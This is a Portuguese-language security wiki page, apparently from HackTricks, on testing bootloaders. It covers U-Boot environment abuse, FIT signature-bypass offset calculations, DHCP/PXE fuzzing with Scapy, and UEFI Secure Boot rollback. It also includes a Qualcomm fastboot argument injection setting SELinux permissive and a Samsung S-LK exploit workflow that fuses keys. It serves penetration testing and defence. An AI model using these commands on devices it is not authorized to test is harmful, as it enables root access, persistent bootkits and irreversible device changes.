# <span class="translation-source-anchor" id="bootloader-testing"></span>Testes do bootloader

{{#include ../../banners/hacktricks-training.md}}

As etapas a seguir são recomendadas para modificar as configurações de inicialização do dispositivo e testar bootloaders como U-Boot e carregadores da classe UEFI. Concentre-se em obter execução de código antecipada, avaliar as proteções de assinatura e reversão e explorar caminhos de recuperação ou inicialização pela rede.

Relacionado: contorno da inicialização segura da MediaTek por meio de patching de bl2_ext:

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>Soluções rápidas para U-Boot e exploração do ambiente

1. Acessar o shell do interpretador
   - Durante a inicialização, pressione uma tecla de interrupção conhecida (geralmente qualquer tecla, 0, espaço ou uma sequência "mágica" específica da placa) antes que `bootcmd` seja executado para acessar o prompt do U-Boot.<sup>[[1]](#references)</sup>

2. Inspecionar o estado e as variáveis de inicialização
   - Comandos úteis:
     - `printenv` (exibe o ambiente)
     - `bdinfo` (informações da placa, endereços de memória)
     - `help bootm; help booti; help bootz` (métodos de inicialização do kernel compatíveis)
     - `help ext4load; help fatload; help tftpboot` (carregadores disponíveis)

3. Modificar os argumentos de inicialização para obter um shell root
   - Acrescente `init=/bin/sh` para que o kernel abra um shell em vez de iniciar o init normal:
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. Inicializar pela rede a partir do servidor TFTP
   - Configure a rede e obtenha um kernel ou uma imagem fit da rede local:
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. Persistir alterações no ambiente
   - Se o armazenamento do ambiente não estiver protegido contra gravação, você poderá manter o controle:
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - Verifique variáveis como `bootcount`, `bootlimit`, `altbootcmd`, `boot_targets` que influenciam os caminhos de fallback. Valores mal configurados podem permitir interrupções repetidas para acessar o shell.

6. Verificar recursos de depuração/inseguros
   - Procure por: `bootdelay` > 0, `autoboot` desativado, `usb start; fatload usb 0:1 ...` sem restrições, possibilidade de usar `loady`/`loads` via serial, `env import` de mídia não confiável e kernels/ramdisks carregados sem verificações de assinatura.

7. Testes de imagem/verificação do U-Boot
   - Se a plataforma alegar oferecer inicialização segura/verificada com imagens FIT, teste imagens não assinadas e adulteradas:
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - A ausência de `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE` ou o comportamento legado `verify=n` geralmente permite inicializar cargas arbitrárias.
   - Não se limite a um simples resultado de permitir/negar: pesquisas recentes sobre FIT mostraram que o próprio caminho de verificação pode ser uma superfície de ataque pré-autenticação. Teste com entradas negativas os dados FIT armazenados externamente (`data-offset`, `data-position`, `data-size`), a seleção de configuração assinada, `loadables` e o tratamento de overlay / `extra-conf`.
   - Se você tiver uma árvore de código-fonte correspondente, `test/vboot/vboot_test.sh` é uma maneira rápida de reproduzir o comportamento de verificação FIT no sandbox do U-Boot antes de mexer no hardware real.<sup>[[10]](#references)</sup>

8. Standard Boot (`bootstd`), `extlinux` e fluxos de inicialização por script
   - Em compilações modernas do U-Boot, `bootcmd` costuma ser apenas um invólucro em torno do Standard Boot. Isso significa que mídias graváveis, PXE ou flash SPI podem se tornar o verdadeiro limite de confiança, mesmo quando o ambiente visível parece inofensivo.
   - O bootmeth `extlinux` procura `extlinux/extlinux.conf` em `/` e `/boot`; o bootmeth de script procura primeiro `boot.scr.uimg` e, em seguida, `boot.scr`. Na inicialização pela rede, o nome do arquivo de script pode vir de `boot_script_dhcp`.
   - Comandos úteis para triagem:
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - Cenários de abuso a testar: mídia USB/SD controlada por um invasor que apareça antes em `boot_targets`, `/boot/extlinux/extlinux.conf` gravável, servidor TFTP malicioso que forneça `boot.scr` ou execução de script via SPI, por meio de `script_offset_f`.
   - Se a plataforma depender da verificação FIT, certifique-se de que as configurações sejam assinadas no nível da configuração, e não apenas por imagem; `required-mode=all` é mais rigoroso do que aceitar qualquer chave obrigatória individual.

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>Dados FIT externos copiados pelo SPL antes da verificação

No carregamento de FIT pelo SPL, uma assinatura de configuração intacta não torna seguros os metadados de payload externo. O U-Boot exclui `data-position`, `data-offset` e `data-size` das propriedades da configuração assinada. Nos caminhos afetados de `load_simple_fit()`, o SPL deriva um deslocamento de origem e o comprimento da cópia desses campos e, em seguida, chama `info->read()` **antes de** verificar o hash da imagem. Assim, um FIT especialmente criado em uma mídia de inicialização gravável pode sobrescrever a RAM sem falsificar uma assinatura. A propriedade assinada `load` normalmente fixa o destino; portanto, primeiro determine se uma cópia grande demais pode alcançar a pilha ou outros dados de controle a partir desse endereço.<sup>[[15]](#references)[[16]](#references)</sup>

Rastreie o carregador real da placa e o mapa de memória, em vez de presumir uma leitura da flash: o carregador de RAM demonstrado chegou a `spl_ram_load_read()` e `memcpy()`. No ponto da chamada, registre `fit_offset` e qualquer endereço-base FIT acrescentado pelo leitor, o comprimento de bloco do carregador (`spl_get_bl_len(info)`), qualquer alinhamento específico do fork, o `read_offset` e o `size` de transferência resultantes, o destino `src_ptr` e a localização do endereço de retorno salvo. Verifique se uma região de origem mapeada e contígua cobre a distância de cópia necessária, se ela se sobrepõe ao destino e se os bytes na posição de origem podem fornecer um ponteiro para dados FIT controlados pelo invasor. A [técnica genérica de sobrescrita parcial do endereço de retorno](../../binary-exploitation/stack-overflow/ret2win/) se aplica quando um ponteiro completo não satisfaz as restrições de alinhamento do carregador.<sup>[[16]](#references)</sup>

Na compilação de teste de 32 bits para AST2600 dos pesquisadores, `src_ptr` era `0x80001000` e o endereço de retorno salvo por `memcpy` ficava em `0x902ffe24`. Eles usaram uma compilação upstream modificada com os auxiliares de posicionamento e alinhamento da pilha do OpenBMC: o leitor de RAM acrescentava uma base FIT de `0x10000`, e esses auxiliares arredondavam o deslocamento de origem para baixo até `ARCH_DMA_MINALIGN` (64 bytes). Um ponteiro little-endian útil em `0x902fffe4` e uma cópia que terminava um byte antes alteraram apenas os três bytes inferiores do endereço de retorno salvo, preservando seu byte superior, sabidamente zero. Já o carregador de RAM upstream usa um comprimento de bloco de um byte; portanto, esse alinhamento de 64 bytes e a solução alternativa de sobrescrita parcial não são requisitos gerais do SPL. Recalcule os endereços, o comprimento de bloco do carregador e a extensão da cópia para cada compilação. No cálculo original abaixo, `fit_offset` designa o acréscimo efetivo da base FIT pelo leitor de RAM, não necessariamente o argumento passado a `load_simple_fit()`.<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

A correção upstream limita tanto o `data-size` bruto quanto o tamanho da transferência **alinhado a blocos** antes de `info->read()`. O caminho de overlay passa a capacidade real do buffer, enquanto outros chamadores usam `CONFIG_SYS_BOOTM_LEN`, que é apenas um limite superior aproximado, não uma prova de que o destino tenha tanta memória livre. Ao avaliar um fork de fornecedor, verifique se essas verificações estão presentes e compare o intervalo de cópia permitido com a pilha SPL real da placa e as regiões reservadas.<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>Superfície de inicialização pela rede (DHCP/PXE) e servidores maliciosos

9. Fuzzing de parâmetros PXE/DHCP
   - O tratamento legado de BOOTP/DHCP do U-Boot já apresentou problemas de segurança de memória. Por exemplo, a CVE‑2024‑42040 descreve a divulgação de memória por meio de respostas DHCP especialmente elaboradas, que podem vazar bytes da memória do U-Boot pela rede.<sup>[[4]](#references)</sup> Exercite os caminhos de código DHCP/PXE com valores excessivamente longos ou em casos extremos (opção 67 bootfile-name, opções do fornecedor, campos file/servername) e observe se há travamentos ou vazamentos.
   - Trecho mínimo de Scapy para testar parâmetros de inicialização durante o boot pela rede:
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - Valide também se os campos de nome de arquivo PXE são passados à lógica do shell/carregador sem sanitização quando encadeados a scripts de provisionamento no sistema operacional.

10. Testes de injeção de comandos por servidor DHCP malicioso
   - Configure um serviço DHCP/PXE malicioso e tente injetar caracteres nos campos de nome de arquivo ou de opções para alcançar interpretadores de comandos em etapas posteriores da cadeia de inicialização. O auxiliar DHCP do Metasploit, `dnsmasq` ou scripts Scapy personalizados funcionam bem. Isole primeiro a rede de laboratório.

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>Modos de recuperação da ROM do SoC que substituem a inicialização normal

Muitos SoCs oferecem um modo "loader" da BootROM que aceita código via USB/UART, mesmo quando as imagens flash são inválidas. Se os fusíveis de inicialização segura não estiverem gravados, isso pode permitir a execução de código arbitrário muito cedo na cadeia.

- NXP i.MX (modo de download serial)
  - Ferramentas: `uuu` (mfgtools3) ou `imx-usb-loader`.
  - Exemplo: `imx-usb-loader u-boot.imx` para carregar e executar um U-Boot personalizado a partir da RAM.
- Allwinner (FEL)
  - Ferramenta: `sunxi-fel`.
  - Exemplo: `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` ou `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`.
- Rockchip (MaskROM)
  - Ferramenta: `rkdeveloptool`.
  - Exemplo: `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin` para preparar um carregador e enviar um U-Boot personalizado.

Verifique se os eFuses/OTP de inicialização segura do dispositivo estão gravados. Caso contrário, os modos de download da BootROM frequentemente contornam qualquer verificação de nível superior (U-Boot, kernel, rootfs), executando diretamente da SRAM/DRAM o payload da primeira etapa.

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>Carregadores de inicialização UEFI/de classe PC: verificações rápidas

11. Adulteração da ESP, reversão e testes de inscrição de chaves
   - Monte a Partição do Sistema EFI (ESP) e procure componentes do carregador: `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi`, caminhos de logotipos de fabricantes.
   - Quando possível, extraia do sistema operacional o estado do Secure Boot e os bancos de dados de chaves:
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - Se a plataforma estiver no Modo de Configuração, aceitar a inscrição de chaves não autenticada ou vier de fábrica com uma Platform Key (PK) de teste/padrão (classe PKfail), um administrador local ou invasor com acesso físico poderá inscrever sua própria KEK/db e manter o Secure Boot aparentemente “ativado” enquanto inicializa binários EFI arbitrários.<sup>[[3]](#references)</sup>
   - Tente inicializar com componentes de inicialização assinados, mas desatualizados ou sabidamente vulneráveis, se as revogações do Secure Boot (dbx) não estiverem atualizadas. Se a plataforma ainda confiar em shims/gerenciadores de inicialização antigos, muitas vezes será possível carregar seu próprio kernel ou `grub.cfg` da ESP para obter persistência.
   - No Windows, hosts corrigidos ainda podem aceitar gerenciadores de inicialização vulneráveis assinados se o assinante `Microsoft Windows Production PCA 2011` continuar ausente da `dbx` do firmware, como observado no BlackX.<sup>[[13]](#references)[[14]](#references)</sup> Um desvio do tipo Baton Drop pode inscrever uma MOK do invasor; um shim legítimo poderá então carregar, em inicializações posteriores, um payload EFI assinado por essa chave.<sup>[[12]](#references)[[13]](#references)</sup> Revogar posteriormente o antigo assinante do Windows não remove a MOK inscrita, portanto, o caminho baseado em shim pode persistir se esse shim continuar sendo considerado confiável.<sup>[[12]](#references)</sup>
   - Antes de testar esse caminho de reversão em uma máquina UEFI autorizada, verifique o **estado efetivo das revogações do firmware**, não apenas o histórico de atualizações do Windows.<sup>[[13]](#references)[[14]](#references)</sup> A Microsoft fornece esta verificação somente de leitura, com PowerShell elevado, para o assinante de 2011 na `dbx`:<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False` é apenas um indício: confirme o componente de inicialização assinado específico e as demais revogações em um laboratório recuperável.<sup>[[12]](#references)[[14]](#references)</sup> Uma atualização pendente do registro ou um certificado de assinatura expirado não equivale a uma revogação `dbx` concluída.<sup>[[13]](#references)[[14]](#references)</sup>

12. Testes de revogação de shim / SBAT / dbx desatualizados
   - Shims antigos assinados pela Microsoft e variantes de fabricantes ainda podem servir como caminho de bootkit na inicialização, no estilo BYOVD, se as revogações estiverem desatualizadas. Em um laboratório isolado, coloque uma versão historicamente vulnerável do shim na ESP e tente encadear o carregamento do seu próprio `grubx64.efi` ou kernel.<sup>[[11]](#references)</sup>
   - Triagem rápida:
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - Se o shim ainda executar apesar de constar na lista de revogações, o firmware/sistema operacional tem atualizações `dbx` desatualizadas ou confia em um carregador derivado que nunca incorporou as proteções SBAT upstream.

13. Falhas na análise de logotipos de inicialização (classe LogoFAIL)
   - Vários firmwares de OEMs/IBVs eram vulneráveis a falhas de análise de imagens no DXE, que processa logotipos de inicialização. Se um invasor puder colocar uma imagem especialmente criada na ESP, em um caminho específico do fabricante (por exemplo, `\EFI\<vendor>\logo\*.bmp`), e reiniciar, pode ser possível executar código durante a inicialização inicial, mesmo com o Secure Boot ativado. Teste se a plataforma aceita logotipos fornecidos pelo usuário e se esses caminhos podem ser gravados pelo sistema operacional.<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Lacunas de confiança no ABL + GBL da Qualcomm para Android (Android 16)

Em dispositivos Android 16 que usam o ABL da Qualcomm para carregar a **Biblioteca Genérica do Carregador de Inicialização (GBL)**, verifique se o ABL **autentica** o aplicativo UEFI que carrega da partição `efisp`. Se o ABL apenas verificar a **presença** de um aplicativo UEFI e não validar assinaturas, uma primitiva de gravação em `efisp` se torna **execução de código não assinado antes do sistema operacional** durante a inicialização.<sup>[[6]](#references)[[7]](#references)</sup>

Verificações práticas e caminhos de abuso:

- **primitiva de escrita em efisp**: É necessário um meio de gravar um aplicativo UEFI personalizado em `efisp` (serviço raiz/privilegiado, falha em um aplicativo do OEM ou caminho de recuperação/fastboot). Sem isso, a lacuna no carregamento do GBL não é diretamente acessível.<sup>[[6]](#references)</sup>
- **injeção de argumentos no fastboot OEM** (falha no ABL): Algumas compilações aceitam tokens adicionais em `fastboot oem set-gpu-preemption` e os acrescentam à linha de comando do kernel. Isso pode ser usado para forçar o SELinux ao modo permissivo, permitindo gravações em partições protegidas:
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  Se o dispositivo estiver corrigido, o comando deverá rejeitar argumentos adicionais.<sup>[[5]](#references)[[6]](#references)</sup>
- **Desbloqueio do bootloader por meio de sinalizadores persistentes**: Uma carga útil na etapa de inicialização pode alterar sinalizadores persistentes de desbloqueio (por exemplo, `is_unlocked=1`, `is_unlocked_critical=1`) para simular `fastboot oem unlock` sem passar pelas verificações de servidor/aprovação do OEM. Isso altera o estado de forma duradoura após a próxima reinicialização.<sup>[[6]](#references)</sup>

Observações defensivas/de triagem:

- Confirme se o ABL verifica a assinatura da carga útil GBL/UEFI proveniente de `efisp`. Caso contrário, trate `efisp` como uma superfície de persistência de alto risco.
- Verifique se os manipuladores fastboot OEM do ABL foram corrigidos para **validar a quantidade de argumentos** e rejeitar tokens adicionais.<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Sobrescrita do callback de download compactado do Samsung S-LK e fusão do KEY2

A PoC do S-LK implementa este caminho USB local para Exynos `s5e8825` e `s5e9925`; o nome do modelo, por si só, não basta para confirmar a compatibilidade.<sup>[[17]](#references)</sup> Ela prepara um carregador através do protocolo de download Odin, avança a saída do download compactado até que o callback de resposta USB possa ser alcançado e substitui esse callback por um ponteiro para o código preparado.<sup>[[19]](#references)</sup> Seu resolvedor deduz o callback, o layout do buffer, as rotinas de E/S de blocos e o mapeamento executável a partir da imagem LK fornecida e rejeita layouts inesperados, mas não consegue confirmar que o dispositivo executa essa mesma imagem.<sup>[[18]](#references)</sup> Ao contrário de um caminho de download do BootROM sem fusíveis, esta abordagem primeiro obtém execução de código dentro do bootloader em execução e, em seguida, altera seu estado de confiança.<sup>[[19]](#references)[[21]](#references)</sup>

Use um arquivo de bootloader original compatível e o PIT do dispositivo, com o material de assinatura esperado por `sign_bl.py`.<sup>[[20]](#references)</sup> O assinador verifica a identidade do produto BL/PIT e os tamanhos das partições antes de gravar as saídas reassinadas.<sup>[[20]](#references)</sup> Compile com Cargo o reassinador Android em Rust do repositório antes de usar o fluxo de assinatura.<sup>[[17]](#references)</sup> O script de compilação chama o resolvedor de deslocamentos e empacota o bootloader e o PIT para o carregador; não reutilize deslocamentos nem um pacote de outra compilação.<sup>[[22]](#references)</sup> Com acesso libusb ao telefone no modo Odin, o fluxo de trabalho documentado é:<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

O carregador valida o pacote e os mapeamentos PIT, chama o serviço OTP para gravar e ativar o Secure Boot KEY2, em seguida, grava as imagens do bootloader e o PIT por meio das rotinas de E/S de blocos do LK, verificando os hashes após a leitura.<sup>[[21]](#references)</sup> **A operação de fusão ocorre antes da gravação**: um erro posterior durante a gravação pode deixar o estado de confiança alterado sem um conjunto completo de imagens compatíveis.<sup>[[21]](#references)</sup> Trate isto como uma operação da cadeia de inicialização que exige atenção à recuperabilidade, não como um desbloqueio de uso geral para outras plataformas Samsung.<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>Cuidados com o hardware

Tenha cuidado ao interagir com a memória flash SPI/NAND durante a inicialização (por exemplo, aterrando pinos para contornar as leituras) e consulte sempre a ficha técnica da memória flash. Curtos-circuitos no momento errado podem corromper o dispositivo ou o programador.

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>Observações e dicas adicionais

- Experimente `env export -t ${loadaddr}` e `env import -t ${loadaddr}` para transferir blocos de ambiente entre a RAM e o armazenamento; algumas plataformas permitem importar o ambiente de mídias removíveis sem autenticação.
- Para obter persistência em sistemas baseados em Linux que inicializam via `extlinux.conf`, geralmente basta modificar a linha `APPEND` (para injetar `init=/bin/sh` ou `rd.break`) na partição de inicialização, quando não há verificações de assinatura.
- Se o alvo usar atualizações de slot duplo/A/B, consulte as técnicas de antirreversão e dessincronização de slots na [visão geral da análise de firmware](README.md) para não deixar passar falhas de confiança restritas ao atualizador, fora do próprio bootloader.
- Se o espaço de usuário fornecer `fw_printenv/fw_setenv`, verifique se `/etc/fw_env.config` corresponde ao armazenamento real do ambiente. Deslocamentos configurados incorretamente permitem ler/gravar na região MTD errada.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Metodologia de testes de segurança de firmware](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [Encontrando o LogoFAIL: os perigos da análise de imagens durante a inicialização do sistema](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail: chaves de plataforma não confiáveis comprometem o Secure Boot no ecossistema UEFI](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [Detalhes do CVE-2024-42040](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [Preempted: desbloqueando a Xiaomi por meio de duas strings não sanitizadas](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Exploração do GBL do Qualcomm Snapdragon 8 Elite permite que invasores desbloqueiem bootloaders](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Arquitetura do Generic Bootloader (GBL)](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg: corrigir a propagação de entrada não confiável para a linha de comando do kernel](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg: adicionar verificação para o comando set-hw-fence-value](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [Incapaz de inicializar: como quebrar a verificação de assinatura FIT do U-Boot](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [Nota sobre vulnerabilidade VU#616257 - carregadores de inicialização shim UEFI assinados pela Microsoft vulneráveis a desvio do Secure Boot](https://kb.cert.org/vuls/id/616257)
- [12] [Bootkit UEFI BlackLotus: mito confirmado](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX: um bootkit UEFI semelhante ao BlackLotus](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [Como gerenciar as revogações do Gerenciador de Inicialização do Windows para alterações no Secure Boot](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [Patch do U-Boot: limitar o tamanho dos dados externos antes de lê-los](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [Benefícios ocultos: contornando a verificação de assinatura no U-Boot SPL](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: Carregamento de código não assinado para S-LK](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [Resolvedor de deslocamento da plataforma S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [Carregador Odin e driver de fusíveis do S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [Fluxo de assinatura do bootloader e do PIT do S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [Payload do carregador S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [Script de compilação do carregador S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
